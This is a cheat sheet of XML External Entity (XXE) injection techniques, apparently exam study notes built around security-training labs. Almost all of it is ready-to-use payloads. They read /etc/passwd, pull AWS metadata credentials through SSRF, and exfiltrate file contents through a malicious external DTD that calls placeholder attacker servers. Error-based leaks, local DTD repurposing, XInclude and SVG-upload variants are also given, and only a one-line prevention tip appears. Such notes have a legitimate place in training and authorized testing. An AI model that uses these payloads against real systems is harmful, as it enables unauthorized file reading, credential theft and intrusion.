# XML External Entity (XXE) Injection: Technique Notes

> Abuse an XML parser that resolves external entities. Find XML anywhere: `Content-Type: application/xml`/`text/xml` bodies, SOAP, SAML, RSS, file uploads (SVG/DOCX), or any endpoint you can switch to XML.

---

## 0. Primer

- Entity: `<!ENTITY name "value">` → referenced `&name;`.
- **External** entity: `<!ENTITY xxe SYSTEM "file:///etc/passwd">` → value loaded from file/URL.
- **Parameter** entity (DTD-only): `<!ENTITY % name "value">` → referenced `%name;`. Used for blind/OOB when regular entities are blocked.

## 1. Find/test

- Any XML body → inject a `DOCTYPE` with an entity, reference it in a field that's reflected in the response.
- No XML? Switch `Content-Type: application/x-www-form-urlencoded` body `foo=bar` → `text/xml` body `<?xml version="1.0"?><foo>bar</foo>`.
- Test each data node for reflection; use the reflected one.

## 2. Retrieve files (in-band)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```
Response echoes `/etc/passwd` after "Invalid product ID:".

## 3. SSRF via XXE
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
```
Reference `&xxe;` → fetches internal URL (e.g. AWS metadata → drill to `/latest/meta-data/iam/security-credentials/<role>` for creds).

## 4. Blind XXE
**a) OOB with regular entity** (detect):
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://BURP-COLLABORATOR"> ]>
```
reference `&xxe;` → DNS/HTTP hit.

**b) OOB with parameter entity** (when regular entities filtered):
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://BURP-COLLABORATOR"> %xxe; ]>
```

**c) Exfiltrate data via malicious external DTD** — host on exploit server:
```xml
<!-- exploit.dtd on your server -->
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://BURP-COLLABORATOR/?x=%file;'>">
%eval;
%exfil;
```
Trigger sent to the app:
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/exploit.dtd"> %xxe; ]>
```
(Use `/etc/hostname`, not `/etc/passwd` — newlines break the URL fetch.)

**d) Retrieve data via error messages** — external DTD:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
Error leaks the file: `java.io.FileNotFoundException: /nonexistent/root:x:0:0:...`

**e) Repurpose a local DTD** (OOB blocked, no external DTD) — load a DTD already on disk and redefine one of its entities:
```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
  <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
  <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
  &#x25;eval; &#x25;error;
'>
%local_dtd;
]>
```
Probe for a local DTD first: `<!DOCTYPE foo [ <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"> %local_dtd; ]>` — no error = file exists.

## 5. XInclude (you control only a sub-value, can't add DOCTYPE)
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```
Put this in the injectable parameter value (e.g. `productId`).

## 6. XXE via file upload (SVG)
Upload an SVG avatar/image:
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg width="128" height="128" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```
The file is rendered → the file contents appear in the image/text.

## 7. Exam one-liners
```
<!ENTITY xxe SYSTEM "file:///etc/passwd">  + &xxe;   → read file
<!ENTITY xxe SYSTEM "http://169.254.169.254/...">    → SSRF
<!ENTITY % xxe SYSTEM "http://COLLAB"> %xxe;          → blind OOB
external exploit.dtd (file+eval+exfil)                → blind exfil
file:///nonexistent/%file; in error entity            → error-based
file:///usr/share/yelp/dtd/docbookx.dtd + redefine    → local DTD repurpose
XInclude parse="text" href="file:///etc/passwd"       → sub-value only
SVG avatar with &xxe;                                  → via upload
Content-Type → text/xml                                → force XML parse
```

## 8. Prevention
Disable DOCTYPE / external entity / parameter entity resolution and XInclude in the XML parser.
